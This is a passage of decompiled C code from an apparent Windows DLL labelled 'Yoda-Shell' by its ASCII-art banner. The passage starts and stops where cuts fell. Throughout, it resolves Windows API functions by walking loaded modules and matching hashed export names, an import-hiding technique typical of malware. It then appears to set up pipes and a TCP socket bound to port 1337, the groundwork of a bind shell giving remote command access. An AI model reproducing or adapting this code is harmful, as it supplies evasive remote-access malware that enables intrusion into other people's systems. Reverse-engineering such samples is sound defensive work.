  memcpy((char *)((__int64)&frame + 0xc0),"                   ____                  \r\n                _.' :", 64);
  memcpy((char *)((__int64)&frame + 0x100),"  `._               \r\n            .-.'`.  ;   .'`.-.           \r", 64);
  memcpy((char *)((__int64)&frame + 0x140),"\n   __      / : ___\\ ;  /___ ; \\      __  \r\n ,'_ \"\"--.:__;\".-.\";", 64);
  memcpy((char *)((__int64)&frame + 0x180),": :\".-.\":__;.--\"\" _`,\r\n :' `.t\"\"--.. '<@.`;_  ',@>` ..--\"\"j.' `;", 64);
  memcpy((char *)((__int64)&frame + 0x1c0),"\r\n      `:-.._J '-.-'L__ `-- ' L_..-;'     \r\n        \"-.__ ;  .-", 64);
  memcpy((char *)((__int64)&frame + 0x200),"\"  \"-.  : __.-\"       \r\n            L ' /.------.\\ ' J          ", 64);
  memcpy((char *)((__int64)&frame + 0x240)," \r\n             \"-.   \"--\"   .-\"            \r\n            __.l\"-", 64);
  memcpy((char *)((__int64)&frame + 0x280),":_JL_;-\";.__           \r\n         .-j/'.;  ;\"\"\"\"  / .'\\\"-.      ", 64);
  memcpy((char *)((__int64)&frame + 0x2c0),"  \r\n       .' /:`. \"-.:     .-\" .';  `.      \r\n    .-\"  / ;  \"-.", 64);
  memcpy((char *)((__int64)&frame + 0x300)," \"-..-\" .-\"  :    \"-.   \r\n .+\"-.  : :      \"-.__.-\"      ;-._   ", 64);
  memcpy((char *)((__int64)&frame + 0x340),"\\  \r\n ; \\  `.; ;                    : : \"+. ; \r\n :  ;   ; ;     ", 64);
  memcpy((char *)((__int64)&frame + 0x380),"               : ;  : \\: \r\n ;  :   ; :                    ;:   ;", 64);
  memcpy((char *)((__int64)&frame + 0x3c0),"  : \r\n: \\  ;  :  ;                  : ;  /  :: \r\n;  ; :   ; :   ", 64);
  memcpy((char *)((__int64)&frame + 0x400),"               ;   :   ;: \r\n:  :  ;  :  ;                : :  ; ", 64);
  memcpy((char *)((__int64)&frame + 0x440)," : ; \r\n;\\    :   ; :                ; ;     ; ; \r\n: `.\"-;   :  ;", 64);
  memcpy((char *)((__int64)&frame + 0x480),"              :  ;    /  ; \r\n ;    -:   ; :              ;  : .-", 64);
  memcpy((char *)((__int64)&frame + 0x4c0),"\"   : \r\n :\\     \\  :  ;            : \\.-\"      : \r\n  ;`.    \\  ;", 64);
  memcpy((char *)((__int64)&frame + 0x500)," :            ;.'_..--  / ; \r\n  :  \"-.  \"-:  ;          :/.\"    ", 64);
  memcpy((char *)((__int64)&frame + 0x540),"  .'  :\r\n   \\         \\ :          ;/  __        :\r\n    \\       ", 64);
  memcpy((char *)((__int64)&frame + 0x580),".-`.\\        /t-\"\"  \":-+.   :\r\n     `.  .-\"    `l    __/ /`. :  ", 64);
  memcpy((char *)((__int64)&frame + 0x5c0),"; ; \\  ;\r\n       \\   .-\" .-\"-.-\"  .' .'j \\  /   ;/ \r\n        \\ /", 64);
  memcpy((char *)((__int64)&frame + 0x600)," .-\"   /.     .'.' ;_:'    ;  \r\n         :-\"\"-.`./-.'     /    `", 64);
  memcpy((char *)((__int64)&frame + 0x640),".___.'   \r\n               \\ `t  ._  /            \r\n             ", 64);
  memcpy((char *)((__int64)&frame + 0x680),"   \"-.t-._:'                \r\n\r\n __     _____      _            ", 64);
  memcpy((char *)((__int64)&frame + 0x6c0),"  _____ _          _ _ \r\n \\ \\   / / _ \\    | |            / ____", 64);
  memcpy((char *)((__int64)&frame + 0x700),"| |        | | |\r\n  \\ \\_/ / | | | __| | __ _ _____| (___ | |__  ", 64);
  memcpy((char *)((__int64)&frame + 0x740)," ___| | |\r\n   \\   /| | | |/ _` |/ _` |______\\___ \\| '_ \\ / _ \\ |", 64);
  memcpy((char *)((__int64)&frame + 0x780)," |\r\n    | | | |_| | (_| | (_| |      ____) | | | |  __/ | |\r\n   ", 64);
  memcpy((char *)((__int64)&frame + 0x7c0)," |_|  \\___/ \\__,_|\\__,_|     |_____/|_| |_|\\___|_|_|\r\n          ", 64);
  memcpy((char *)((__int64)&frame + 0x800),"                                             \r\n                 ", 64);
  memcpy((char *)((__int64)&frame + 0x840),"                                      \r\n", 41);
  frame.f_890 = 0;
  frame.f_898 = 0;
  sub_180050caf((__int64)&frame + 0x88);
  v1 = (void **)SECOND_GIVEN();
  v2 = *(void **)((__int64)v1[3] + 0x20);
  while (true) {
    v3 = part1_FUN_18003cede(v2,&v4,&v5);
    v6 = *(_DWORD *)(v5 + 60);
    if (*(_WORD *)(v5 + (unsigned __int64)v6 + 24) == 523) {
      v7 = *(_DWORD *)(v5 + (unsigned __int64)v6 + 136);
      if (v7 != 0) {
        v8 = v5 + v7;
        v9 = (int *)(v8 + 24);
        v10 = (int *)(v8 + 32);
        v11 = (unsigned int)*v10;
        for (v12 = (unsigned int)*v9; v12 != 0; v12--) {
          v13 = part2_FUN_18003cede(v5, v12, v11);
          if ((((unsigned int)v13 << 24 | (unsigned int)v13 >> 8) << 27 | ((unsigned int)v13 << 24 | (unsigned int)v13 >> 8) >> 5) + ((((unsigned int)v3 << 22 | (unsigned int)v3 >> 10) << 29 | ((unsigned int)v3 << 22 | (unsigned int)v3 >> 10) >> 3) + (unsigned int)v4) == 0x726774c) {
            goto LABEL_180044870;
          }
        }
      }
    }
    v2 = v2->f_0;
  }
LABEL_180044870:
  v14 = v5 + v7;
  v15 = (int *)(v14 + 36);
  v16 = (int *)(v14 + 28);
  v17 = (int *)(v5 + (((unsigned __int64)v12 - 1 & 0xffffffffffff0000ULL | (unsigned __int64)*(_WORD *)(v5 + (v12 * 2 + (unsigned __int64)(unsigned int)*v15) - 2)) * 4 + (unsigned __int64)(unsigned int)*v16));
  v18 = (*(code *)(__int64)(v5 + (unsigned __int64)(unsigned int)*v17))(0, 0, a3, a4, frame.f_10, frame.f_18, frame.f_20, frame.f_28, frame.f_30, frame.f_38, frame.f_40, frame.f_48);
  frame.f_890 = v18;
  sub_180050caf((__int64)&frame + 0x98);
  v19 = (void **)SECOND_GIVEN();
  v20 = *(void **)((__int64)v19[3] + 0x20);
  while (true) {
    v21 = part1_FUN_18003cede(v20,&v22,&v23);
    v24 = *(_DWORD *)(v23 + 60);
    if (*(_WORD *)(v23 + (unsigned __int64)v24 + 24) == 523) {
      v25 = *(_DWORD *)(v23 + (unsigned __int64)v24 + 136);
      if (v25 != 0) {
        v26 = v23 + v25;
        v27 = (int *)(v26 + 24);
        v28 = (int *)(v26 + 32);
        v29 = (unsigned int)*v28;
        for (v30 = (unsigned int)*v27; v30 != 0; v30--) {
          v31 = part2_FUN_18003cede(v23, v30, v29);
          if ((((unsigned int)v31 << 24 | (unsigned int)v31 >> 8) << 27 | ((unsigned int)v31 << 24 | (unsigned int)v31 >> 8) >> 5) + ((((unsigned int)v21 << 22 | (unsigned int)v21 >> 10) << 29 | ((unsigned int)v21 << 22 | (unsigned int)v21 >> 10) >> 3) + (unsigned int)v22) == 0x726774c) {
            goto LAB_180044870_33;
          }
        }
      }
    }
    v20 = v20->f_0;
  }
LAB_180044870_33:
  v32 = v23 + v25;
  v33 = (int *)(v32 + 36);
  v34 = (int *)(v32 + 28);
  v35 = (int *)(v23 + (((unsigned __int64)v30 - 1 & 0xffffffffffff0000ULL | (unsigned __int64)*(_WORD *)(v23 + (v30 * 2 + (unsigned __int64)(unsigned int)*v33) - 2)) * 4 + (unsigned __int64)(unsigned int)*v34));
  v36 = (*(code *)(__int64)(v23 + (unsigned __int64)(unsigned int)*v35))(0, 0, 0, 0, frame.f_10, frame.f_18, frame.f_20, frame.f_28, frame.f_30, frame.f_38, frame.f_40, frame.f_48);
  v37 = frame.f_10;
  v38 = frame.f_18;
  frame.f_898 = v36;
  if (frame.f_890 == 0) {
    UNRECOVERED();
  }
  if (v36 == 0) {
    UNRECOVERED();
  }
  frame.f_18 = v38;
  frame.f_10 = v37;
  sub_180050caf(0);
  v39 = (void **)SECOND_GIVEN();
  v40 = *(void **)((__int64)v39[3] + 0x20);
  while (true) {
    v41 = part1_FUN_18003cede(v40,&v42,&v43);
    v44 = *(_DWORD *)(v43 + 60);
    if (*(_WORD *)(v43 + (unsigned __int64)v44 + 24) == 523) {
      v45 = *(_DWORD *)(v43 + (unsigned __int64)v44 + 136);
      if (v45 != 0) {
        v46 = v43 + v45;
        v47 = (int *)(v46 + 24);
        v48 = (int *)(v46 + 32);
        v49 = (unsigned int)*v48;
        for (v50 = (unsigned int)*v47; v50 != 0; v50--) {
          v51 = part2_FUN_18003cede(v43, v50, v49);
          if ((((unsigned int)v51 << 24 | (unsigned int)v51 >> 8) << 27 | ((unsigned int)v51 << 24 | (unsigned int)v51 >> 8) >> 5) + ((((unsigned int)v41 << 22 | (unsigned int)v41 >> 10) << 29 | ((unsigned int)v41 << 22 | (unsigned int)v41 >> 10) >> 3) + (unsigned int)v42) == -0x1aac5ba8) {
            goto LAB_180044870_53;
          }
        }
      }
    }
    v40 = v40->f_0;
  }
LAB_180044870_53:
  v52 = v43 + v45;
  v53 = (int *)(v52 + 36);
  v54 = (int *)(v52 + 28);
  v55 = (int *)(v43 + (((unsigned __int64)v50 - 1 & 0xffffffffffff0000ULL | (unsigned __int64)*(_WORD *)(v43 + (v50 * 2 + (unsigned __int64)(unsigned int)*v53) - 2)) * 4 + (unsigned __int64)(unsigned int)*v54));
  v56 = (*(code *)(__int64)(v43 + (unsigned __int64)(unsigned int)*v55))(0, 0, 4096, 4, frame.f_10, frame.f_18, frame.f_20, frame.f_28, frame.f_30, frame.f_38, frame.f_40, frame.f_48);
  v57 = frame.f_10;
  v58 = frame.f_18;
  frame.f_70 = v56;
  if (v56 == 0) {
    UNRECOVERED();
  }
  sub_1800445ad();
  sub_18004f60e();
  frame.f_18 = v58;
  frame.f_10 = v57;
  sub_180050caf(0);
  v59 = (void **)SECOND_GIVEN();
  v60 = *(void **)((__int64)v59[3] + 0x20);
  while (true) {
    v61 = part1_FUN_18003cede(v60,&v62,&v63);
    v64 = *(_DWORD *)(v63 + 60);
    if (*(_WORD *)(v63 + (unsigned __int64)v64 + 24) == 523) {
      v65 = *(_DWORD *)(v63 + (unsigned __int64)v64 + 136);
      if (v65 != 0) {
        v66 = v63 + v65;
        v67 = (int *)(v66 + 24);
        v68 = (int *)(v66 + 32);
        v69 = (unsigned int)*v68;
        for (v70 = (unsigned int)*v67; v70 != 0; v70--) {
          v71 = part2_FUN_18003cede(v63, v70, v69);
          if ((((unsigned int)v71 << 24 | (unsigned int)v71 >> 8) << 27 | ((unsigned int)v71 << 24 | (unsigned int)v71 >> 8) >> 5) + ((((unsigned int)v61 << 22 | (unsigned int)v61 >> 10) << 29 | ((unsigned int)v61 << 22 | (unsigned int)v61 >> 10) >> 3) + (unsigned int)v62) == -0x1aac5ba8) {
            goto LAB_180044870_71;
          }
        }
      }
    }
    v60 = v60->f_0;
  }
LAB_180044870_71:
  v72 = v63 + v65;
  v73 = (int *)(v72 + 36);
  v74 = (int *)(v72 + 28);
  v75 = (int *)(v63 + (((unsigned __int64)v70 - 1 & 0xffffffffffff0000ULL | (unsigned __int64)*(_WORD *)(v63 + (v70 * 2 + (unsigned __int64)(unsigned int)*v73) - 2)) * 4 + (unsigned __int64)(unsigned int)*v74));
  v76 = (*(code *)(__int64)(v63 + (unsigned __int64)(unsigned int)*v75))(0, 0, 4096, 4, frame.f_10, frame.f_18, frame.f_20, frame.f_28, frame.f_30, frame.f_38, frame.f_40, frame.f_48);
  v77 = frame.f_10;
  v78 = frame.f_18;
  *(__int64 *)(frame.f_70 + 48) = v76;
  if (v76 == 0) {
    UNRECOVERED();
  }
  frame.f_18 = v78;
  frame.f_10 = v77;
  sub_180050caf(0);
  v79 = (void **)SECOND_GIVEN();
  v80 = *(void **)((__int64)v79[3] + 0x20);
  while (true) {
    v81 = part1_FUN_18003cede(v80,&v82,&v83);
    v84 = *(_DWORD *)(v83 + 60);
    if (*(_WORD *)(v83 + (unsigned __int64)v84 + 24) == 523) {
      v85 = *(_DWORD *)(v83 + (unsigned __int64)v84 + 136);
      if (v85 != 0) {
        v86 = v83 + v85;
        v87 = (int *)(v86 + 24);
        v88 = (int *)(v86 + 32);
        v89 = (unsigned int)*v88;
        for (v90 = (unsigned int)*v87; v90 != 0; v90--) {
          v91 = part2_FUN_18003cede(v83, v90, v89);
          if ((((unsigned int)v91 << 24 | (unsigned int)v91 >> 8) << 27 | ((unsigned int)v91 << 24 | (unsigned int)v91 >> 8) >> 5) + ((((unsigned int)v81 << 22 | (unsigned int)v81 >> 10) << 29 | ((unsigned int)v81 << 22 | (unsigned int)v81 >> 10) >> 3) + (unsigned int)v82) == -0x1aac5ba8) {
            goto LAB_180044870_89;
          }
        }
      }
    }
    v80 = v80->f_0;
  }
LAB_180044870_89:
  v92 = v83 + v85;
  v93 = (int *)(v92 + 36);
  v94 = (int *)(v92 + 28);
  v95 = (int *)(v83 + (((unsigned __int64)v90 - 1 & 0xffffffffffff0000ULL | (unsigned __int64)*(_WORD *)(v83 + (v90 * 2 + (unsigned __int64)(unsigned int)*v93) - 2)) * 4 + (unsigned __int64)(unsigned int)*v94));
  v96 = (*(code *)(__int64)(v83 + (unsigned __int64)(unsigned int)*v95))(0, 0, 4096, 4, frame.f_10, frame.f_18, frame.f_20, frame.f_28, frame.f_30, frame.f_38, frame.f_40, frame.f_48);
  v97 = frame.f_10;
  v98 = frame.f_18;
  *(__int64 *)(frame.f_70 + 56) = v96;
  if (v96 == 0) {
    UNRECOVERED();
  }
  frame.f_18 = v98;
  frame.f_10 = v97;
  sub_180050caf(0);
  v99 = (void **)SECOND_GIVEN();
  v100 = *(void **)((__int64)v99[3] + 0x20);
  while (true) {
    v101 = part1_FUN_18003cede(v100,&v102,&v103);
    v104 = *(_DWORD *)(v103 + 60);
    if (*(_WORD *)(v103 + (unsigned __int64)v104 + 24) == 523) {
      v105 = *(_DWORD *)(v103 + (unsigned __int64)v104 + 136);
      if (v105 != 0) {
        v106 = v103 + v105;
        v107 = (int *)(v106 + 24);
        v108 = (int *)(v106 + 32);
        v109 = (unsigned int)*v108;
        for (v110 = (unsigned int)*v107; v110 != 0; v110--) {
          v111 = part2_FUN_18003cede(v103, v110, v109);
          if ((((unsigned int)v111 << 24 | (unsigned int)v111 >> 8) << 27 | ((unsigned int)v111 << 24 | (unsigned int)v111 >> 8) >> 5) + ((((unsigned int)v101 << 22 | (unsigned int)v101 >> 10) << 29 | ((unsigned int)v101 << 22 | (unsigned int)v101 >> 10) >> 3) + (unsigned int)v102) == -0x1aac5ba8) {
            goto LAB_180044870_107;
          }
        }
      }
    }
    v100 = v100->f_0;
  }
LAB_180044870_107:
  v112 = v103 + v105;
  v113 = (int *)(v112 + 36);
  v114 = (int *)(v112 + 28);
  v115 = (int *)(v103 + (((unsigned __int64)v110 - 1 & 0xffffffffffff0000ULL | (unsigned __int64)*(_WORD *)(v103 + (v110 * 2 + (unsigned __int64)(unsigned int)*v113) - 2)) * 4 + (unsigned __int64)(unsigned int)*v114));
  v116 = (*(code *)(__int64)(v103 + (unsigned __int64)(unsigned int)*v115))(0, 0, 4096, 4, frame.f_10, frame.f_18, frame.f_20, frame.f_28, frame.f_30, frame.f_38, frame.f_40, frame.f_48);
  v117 = frame.f_10;
  v118 = frame.f_18;
  *(__int64 *)(frame.f_70 + 80) = v116;
  if (v116 == 0) {
    UNRECOVERED();
  }
  sub_1800445ad();
  frame.f_18 = v118;
  frame.f_10 = v117;
  sub_180050caf((unsigned __int64)v116 & 0xffffffffffff0000ULL | (unsigned __int64)514);
  v119 = (void **)SECOND_GIVEN();
  v120 = *(void **)((__int64)v119[3] + 0x20);
  while (true) {
    v121 = part1_FUN_18003cede(v120,&v122,&v123);
    v124 = *(_DWORD *)(v123 + 60);
    if (*(_WORD *)(v123 + (unsigned __int64)v124 + 24) == 523) {
      v125 = *(_DWORD *)(v123 + (unsigned __int64)v124 + 136);
      if (v125 != 0) {
        v126 = v123 + v125;
        v127 = (int *)(v126 + 24);
        v128 = (int *)(v126 + 32);
        v129 = (unsigned int)*v128;
        for (v130 = (unsigned int)*v127; v130 != 0; v130--) {
          v131 = part2_FUN_18003cede(v123, v130, v129);
          if ((((unsigned int)v131 << 24 | (unsigned int)v131 >> 8) << 27 | ((unsigned int)v131 << 24 | (unsigned int)v131 >> 8) >> 5) + ((((unsigned int)v121 << 22 | (unsigned int)v121 >> 10) << 29 | ((unsigned int)v121 << 22 | (unsigned int)v121 >> 10) >> 3) + (unsigned int)v122) == 0x6b8029) {
            goto LAB_180044870_125;
          }
        }
      }
    }
    v120 = v120->f_0;
  }
LAB_180044870_125:
  v132 = v123 + v125;
  v133 = (int *)(v132 + 36);
  v134 = (int *)(v132 + 28);
  v135 = (int *)(v123 + (((unsigned __int64)v130 - 1 & 0xffffffffffff0000ULL | (unsigned __int64)*(_WORD *)(v123 + (v130 * 2 + (unsigned __int64)(unsigned int)*v133) - 2)) * 4 + (unsigned __int64)(unsigned int)*v134));
  v136 = (*(code *)(__int64)(v123 + (unsigned __int64)(unsigned int)*v135))(0, 0, 4096, 0, frame.f_10, frame.f_18, frame.f_20, frame.f_28, frame.f_30, frame.f_38, frame.f_40, frame.f_48);
  v137 = frame.f_10;
  v138 = frame.f_18;
  if ((int)v136 != 0) {
    UNRECOVERED();
  }
  sub_1800445ad();
  frame.f_878 = 24;
  frame.f_888 = 1;
  frame.f_880 = 0;
  frame.f_18 = v138;
  frame.f_10 = v137;
  sub_180050caf(frame.f_70 + 24);
  v139 = (void **)SECOND_GIVEN();
  v140 = *(void **)((__int64)v139[3] + 0x20);
  while (true) {
    v141 = part1_FUN_18003cede(v140,&v142,&v143);
    v144 = *(_DWORD *)(v143 + 60);
    if (*(_WORD *)(v143 + (unsigned __int64)v144 + 24) == 523) {
      v145 = *(_DWORD *)(v143 + (unsigned __int64)v144 + 136);
      if (v145 != 0) {
        v146 = v143 + v145;
        v147 = (int *)(v146 + 24);
        v148 = (int *)(v146 + 32);
        v149 = (unsigned int)*v148;
        for (v150 = (unsigned int)*v147; v150 != 0; v150--) {
          v151 = part2_FUN_18003cede(v143, v150, v149);
          if ((((unsigned int)v151 << 24 | (unsigned int)v151 >> 8) << 27 | ((unsigned int)v151 << 24 | (unsigned int)v151 >> 8) >> 5) + ((((unsigned int)v141 << 22 | (unsigned int)v141 >> 10) << 29 | ((unsigned int)v141 << 22 | (unsigned int)v141 >> 10) >> 3) + (unsigned int)v142) == 0xeafcf3e) {
            goto LAB_180044870_142;
          }
        }
      }
    }
    v140 = v140->f_0;
  }
LAB_180044870_142:
  v152 = v143 + v145;
  v153 = (int *)(v152 + 36);
  v154 = (int *)(v152 + 28);
  v155 = (int *)(v143 + (((unsigned __int64)v150 - 1 & 0xffffffffffff0000ULL | (unsigned __int64)*(_WORD *)(v143 + (v150 * 2 + (unsigned __int64)(unsigned int)*v153) - 2)) * 4 + (unsigned __int64)(unsigned int)*v154));
  v156 = (*(code *)(__int64)(v143 + (unsigned __int64)(unsigned int)*v155))(0, 0,(__int64)&frame + 0x878, 0, frame.f_10, frame.f_18, frame.f_20, frame.f_28, frame.f_30, frame.f_38, frame.f_40, frame.f_48);
  v157 = frame.f_10;
  v158 = frame.f_18;
  if ((int)v156 == 0) {
    UNRECOVERED();
  }
  sub_1800445ad();
  frame.f_878 = 24;
  frame.f_888 = 1;
  frame.f_880 = 0;
  frame.f_18 = v158;
  frame.f_10 = v157;
  sub_180050caf(frame.f_70 + 16);
  v159 = (void **)SECOND_GIVEN();
  v160 = *(void **)((__int64)v159[3] + 0x20);
  while (true) {
    v161 = part1_FUN_18003cede(v160,&v162,&v163);
    v164 = *(_DWORD *)(v163 + 60);
    if (*(_WORD *)(v163 + (unsigned __int64)v164 + 24) == 523) {
      v165 = *(_DWORD *)(v163 + (unsigned __int64)v164 + 136);
      if (v165 != 0) {
        v166 = v163 + v165;
        v167 = (int *)(v166 + 24);
        v168 = (int *)(v166 + 32);
        v169 = (unsigned int)*v168;
        for (v170 = (unsigned int)*v167; v170 != 0; v170--) {
          v171 = part2_FUN_18003cede(v163, v170, v169);
          if ((((unsigned int)v171 << 24 | (unsigned int)v171 >> 8) << 27 | ((unsigned int)v171 << 24 | (unsigned int)v171 >> 8) >> 5) + ((((unsigned int)v161 << 22 | (unsigned int)v161 >> 10) << 29 | ((unsigned int)v161 << 22 | (unsigned int)v161 >> 10) >> 3) + (unsigned int)v162) == 0xeafcf3e) {
            goto LAB_180044870_160;
          }
        }
      }
    }
    v160 = v160->f_0;
  }
LAB_180044870_160:
  v172 = v163 + v165;
  v173 = (int *)(v172 + 36);
  v174 = (int *)(v172 + 28);
  v175 = (int *)(v163 + (((unsigned __int64)v170 - 1 & 0xffffffffffff0000ULL | (unsigned __int64)*(_WORD *)(v163 + (v170 * 2 + (unsigned __int64)(unsigned int)*v173) - 2)) * 4 + (unsigned __int64)(unsigned int)*v174));
  v176 = (*(code *)(__int64)(v163 + (unsigned __int64)(unsigned int)*v175))(0, 0,(__int64)&frame + 0x878, 0, frame.f_10, frame.f_18, frame.f_20, frame.f_28, frame.f_30, frame.f_38, frame.f_40, frame.f_48);
  v177 = frame.f_10;
  v178 = frame.f_18;
  if ((int)v176 == 0) {
    UNRECOVERED();
  }
  sub_1800445ad();
  sub_1800445ad();
  frame.f_18 = v178;
  frame.f_10 = v177;
  sub_180050caf(2);
  v179 = (void **)SECOND_GIVEN();
  v180 = *(void **)((__int64)v179[3] + 0x20);
  while (true) {
    v181 = part1_FUN_18003cede(v180,&v182,&v183);
    v184 = *(_DWORD *)(v183 + 60);
    if (*(_WORD *)(v183 + (unsigned __int64)v184 + 24) == 523) {
      v185 = *(_DWORD *)(v183 + (unsigned __int64)v184 + 136);
      if (v185 != 0) {
        v186 = v183 + v185;
        v187 = (int *)(v186 + 24);
        v188 = (int *)(v186 + 32);
        v189 = (unsigned int)*v188;
        for (v190 = (unsigned int)*v187; v190 != 0; v190--) {
          v191 = part2_FUN_18003cede(v183, v190, v189);
          if ((((unsigned int)v191 << 24 | (unsigned int)v191 >> 8) << 27 | ((unsigned int)v191 << 24 | (unsigned int)v191 >> 8) >> 5) + ((((unsigned int)v181 << 22 | (unsigned int)v181 >> 10) << 29 | ((unsigned int)v181 << 22 | (unsigned int)v181 >> 10) >> 3) + (unsigned int)v182) == -0x127c1646) {
            goto LAB_180044870_178;
          }
        }
      }
    }
    v180 = v180->f_0;
  }
LAB_180044870_178:
  v192 = v183 + v185;
  v193 = (int *)(v192 + 36);
  v194 = (int *)(v192 + 28);
  v195 = (int *)(v183 + (((unsigned __int64)v190 - 1 & 0xffffffffffff0000ULL | (unsigned __int64)*(_WORD *)(v183 + (v190 * 2 + (unsigned __int64)(unsigned int)*v193) - 2)) * 4 + (unsigned __int64)(unsigned int)*v194));
  v196 = (*(code *)(__int64)(v183 + (unsigned __int64)(unsigned int)*v195))(0, 0, 6, 0, frame.f_10, frame.f_18, frame.f_20, frame.f_28, frame.f_30, frame.f_38, frame.f_40, frame.f_48);
  v197 = frame.f_10;
  v198 = frame.f_18;
  *(__int64 *)frame.f_70 = (int)v196;
  if ((int)v196 == -1) {
    UNRECOVERED();
  }
  frame.f_8d8 = 2;
  frame.f_8dc = 0;
  frame.f_8da = 14597;
  frame.f_18 = v198;
  frame.f_10 = v197;
  sub_180050caf((__int64)(int)v196);
  v199 = (void **)SECOND_GIVEN();
  v200 = *(void **)((__int64)v199[3] + 0x20);
  while (true) {
    v201 = part1_FUN_18003cede(v200,&v202,&v203);
    v204 = *(_DWORD *)(v203 + 60);
    if (*(_WORD *)(v203 + (unsigned __int64)v204 + 24) == 523) {
      v205 = *(_DWORD *)(v203 + (unsigned __int64)v204 + 136);
      if (v205 != 0) {
        v206 = v203 + v205;
        v207 = (int *)(v206 + 24);
        v208 = (int *)(v206 + 32);
        v209 = (unsigned int)*v208;
        for (v210 = (unsigned int)*v207; v210 != 0; v210--) {
          v211 = part2_FUN_18003cede(v203, v210, v209);
          if ((((unsigned int)v211 << 24 | (unsigned int)v211 >> 8) << 27 | ((unsigned int)v211 << 24 | (unsigned int)v211 >> 8) >> 5) + ((((unsigned int)v201 << 22 | (unsigned int)v201 >> 10) << 29 | ((unsigned int)v201 << 22 | (unsigned int)v201 >> 10) >> 3) + (unsigned int)v202) == 0x6737dbc2) {
            goto LAB_180044870_196;
          }
        }
      }
    }
    v200 = v200->f_0;
  }
LAB_180044870_196:
  v212 = v203 + v205;
  v213 = (int *)(v212 + 36);
  v214 = (int *)(v212 + 28);
  v215 = (int *)(v203 + (((unsigned __int64)v210 - 1 & 0xffffffffffff0000ULL | (unsigned __int64)*(_WORD *)(v203 + (v210 * 2 + (unsigned __int64)(unsigned int)*v213) - 2)) * 4 + (unsigned __int64)(unsigned int)*v214));
  v216 = (*(code *)(__int64)(v203 + (unsigned __int64)(unsigned int)*v215))(0, 0, 16, 0, frame.f_10, frame.f_18, frame.f_20, frame.f_28, frame.f_30, frame.f_38, frame.f_40, frame.f_48);
  frame.f_78 = (int)v216;
  if ((int)v216 != 0) {
    UNRECOVERED();
  }
  sub_180050caf(0xfffffff5LL);
  v217 = (void **)SECOND_GIVEN();
  v218 = *(void **)((__int64)v217[3] + 0x20);
  while (true) {
    v219 = part1_FUN_18003cede(v218,&v220,&v221);
    v222 = *(_DWORD *)(v221 + 60);
    if (*(_WORD *)(v221 + (unsigned __int64)v222 + 24) == 523) {
      v223 = *(_DWORD *)(v221 + (unsigned __int64)v222 + 136);
      if (v223 != 0) {
        v224 = v221 + v223;
        v225 = (int *)(v224 + 24);
        v226 = (int *)(v224 + 32);
        v227 = (unsigned int)*v226;
        for (v228 = (unsigned int)*v225; v228 != 0; v228--) {
          v229 = part2_FUN_18003cede(v221, v228, v227);
          if ((((unsigned int)v229 << 24 | (unsigned int)v229 >> 8) << 27 | ((unsigned int)v229 << 24 | (unsigned int)v229 >> 8) >> 5) + ((((unsigned int)v219 << 22 | (unsigned int)v219 >> 10) << 29 | ((unsigned int)v219 << 22 | (unsigned int)v219 >> 10) >> 3) + (unsigned int)v220) == 0x53cabb18) {
            goto LAB_180044870_213;
          }
        }
      }
    }
    v218 = v218->f_0;
  }
LAB_180044870_213:
  v230 = v221 + v223;
  v231 = (int *)(v230 + 36);
  v232 = (int *)(v230 + 28);
  v233 = (int *)(v221 + (((unsigned __int64)v228 - 1 & 0xffffffffffff0000ULL | (unsigned __int64)*(_WORD *)(v221 + (v228 * 2 + (unsigned __int64)(unsigned int)*v231) - 2)) * 4 + (unsigned __int64)(unsigned int)*v232));
  v234 = (*(code *)(__int64)(v221 + (unsigned __int64)(unsigned int)*v233))();
  frame.f_8 = v234;
  *(int *)&frame = 0;
  if (v234 == -1) {
    UNRECOVERED();
  }
  sub_180050caf(v234);
  v235 = (void **)SECOND_GIVEN();
  v236 = *(void **)((__int64)v235[3] + 0x20);
  while (true) {
    v237 = part1_FUN_18003cede(v236,&v238,&v239);
    v240 = *(_DWORD *)(v239 + 60);
    if (*(_WORD *)(v239 + (unsigned __int64)v240 + 24) == 523) {
      v241 = *(_DWORD *)(v239 + (unsigned __int64)v240 + 136);
      if (v241 != 0) {
        v242 = v239 + v241;
        v243 = (int *)(v242 + 24);
        v244 = (int *)(v242 + 32);
        v245 = (unsigned int)*v244;
        for (v246 = (unsigned int)*v243; v246 != 0; v246--) {
          v247 = part2_FUN_18003cede(v239, v246, v245);
          if ((((unsigned int)v247 << 24 | (unsigned int)v247 >> 8) << 27 | ((unsigned int)v247 << 24 | (unsigned int)v247 >> 8) >> 5) + ((((unsigned int)v237 << 22 | (unsigned int)v237 >> 10) << 29 | ((unsigned int)v237 << 22 | (unsigned int)v237 >> 10) >> 3) + (unsigned int)v238) == 0x5dcb5d71) {
            goto LAB_180044870_231;
          }
        }
      }
    }
    v236 = v236->f_0;
  }
LAB_180044870_231:
  v248 = v239 + v241;
  v249 = (int *)(v248 + 36);
  v250 = (int *)(v248 + 28);
  v251 = (int *)(v239 + (((unsigned __int64)v246 - 1 & 0xffffffffffff0000ULL | (unsigned __int64)*(_WORD *)(v239 + (v246 * 2 + (unsigned __int64)(unsigned int)*v249) - 2)) * 4 + (unsigned __int64)(unsigned int)*v250));
  (*(code *)(__int64)(v239 + (unsigned __int64)(unsigned int)*v251))(0, 0, 3586,&frame);
  sub_180021fba();
  sub_180050caf(*(__int64 *)frame.f_70);
  v252 = (void **)SECOND_GIVEN();
  v253 = *(void **)((__int64)v252[3] + 0x20);
  while (true) {
    v254 = part1_FUN_18003cede(v253,&v255,&v256);
    v257 = *(_DWORD *)(v256 + 60);
    if (*(_WORD *)(v256 + (unsigned __int64)v257 + 24) == 523) {
      v258 = *(_DWORD *)(v256 + (unsigned __int64)v257 + 136);
      if (v258 != 0) {
        v259 = v256 + v258;
        v260 = (int *)(v259 + 24);
        v261 = (int *)(v259 + 32);
        v262 = (unsigned int)*v261;
        for (v263 = (unsigned int)*v260; v263 != 0; v263--) {
          v264 = part2_FUN_18003cede(v256, v263, v262);
          if ((((unsigned int)v264 << 24 | (unsigned int)v264 >> 8) << 27 | ((unsigned int)v264 << 24 | (unsigned int)v264 >> 8) >> 5) + ((((unsigned int)v254 << 22 | (unsigned int)v254 >> 10) << 29 | ((unsigned int)v254 << 22 | (unsigned int)v254 >> 10) >> 3) + (unsigned int)v255) == -0xc71649) {
            goto LAB_180044870_247;
          }
        }
      }
    }
    v253 = v253->f_0;
  }
LAB_180044870_247:
  v265 = v256 + v258;
  v266 = (int *)(v265 + 36);
  v267 = (int *)(v265 + 28);
  v268 = (int *)(v256 + (((unsigned __int64)v263 - 1 & 0xffffffffffff0000ULL | (unsigned __int64)*(_WORD *)(v256 + (v263 * 2 + (unsigned __int64)(unsigned int)*v266) - 2)) * 4 + (unsigned __int64)(unsigned int)*v267));
  v269 = frame.f_0;
